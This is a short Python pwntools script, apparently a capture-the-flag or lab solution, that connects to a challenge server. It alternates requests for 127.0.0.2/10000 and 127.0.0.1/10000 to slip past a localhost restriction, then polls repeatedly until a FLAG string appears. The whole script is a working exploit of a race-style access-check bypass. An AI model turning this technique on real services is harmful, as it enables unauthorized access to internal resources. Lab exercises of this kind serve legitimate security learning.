from pwn import *

HOST = 'up.zoolab.org'
PORT = 10932

VALID_EXTERNAL_HOST = b"127.0.0.2/10000"
LOCALHOST = b"127.0.0.1/10000"

context.update(arch='amd64', os='linux', log_level='info')

conn = remote(HOST, PORT)
conn.recvuntil(b"What do you want to do? ")

conn.sendline(b'g')
conn.sendline(VALID_EXTERNAL_HOST)
conn.sendline(b'g')
conn.sendline(LOCALHOST)
conn.recvuntil(b"What do you want to do? ")

for i in range(10):
    conn.sendline(b'v')
    output = conn.recvuntil(b"What do you want to do? ")
    output_str = output.decode().strip()

    if "FLAG{" in output_str.upper():
        print(output_str)
        break

conn.close()